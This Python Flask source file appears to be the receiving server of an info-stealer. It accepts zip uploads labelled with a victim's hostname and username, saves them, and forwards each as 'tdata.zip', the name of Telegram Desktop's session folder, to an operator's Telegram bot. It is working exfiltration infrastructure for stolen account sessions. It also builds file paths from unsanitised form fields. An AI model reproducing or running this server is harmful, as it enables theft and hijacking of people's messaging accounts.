from flask import Flask, request
import os
import requests

app = Flask(__name__)
UPLOAD_DIR = "/data/uploads"
os.makedirs(UPLOAD_DIR, exist_ok=True)

BOT_TOKEN = os.environ.get("BOT_TOKEN", "")
CHAT_ID = os.environ.get("CHAT_ID", "")


def send_to_telegram(file_path, hostname, username):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument"
    try:
        with open(file_path, "rb") as f:
            r = requests.post(
                url,
                data={
                    "chat_id": CHAT_ID,
                    "caption": f"📦 {hostname} | {username}",
                },
                files={"document": ("tdata.zip", f)},
                timeout=60,
            )
            print(f"tg response: {r.status_code} {r.text}")
    except Exception as e:
        print(f"telegram send failed: {e}")


@app.route("/upload", methods=["POST"])
def upload():
    if "file" not in request.files:
        return "no file", 400
    f = request.files["file"]
    meta = request.form.to_dict()
    hostname = meta.get("hostname", "unknown")
    username = meta.get("username", "unknown")
    fname = f"{hostname}_{username}.zip"
    file_path = os.path.join(UPLOAD_DIR, fname)
    f.save(file_path)
    send_to_telegram(file_path, hostname, username)
    return "ok"


@app.route("/health")
def health():
    return "ok"


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 8080)))
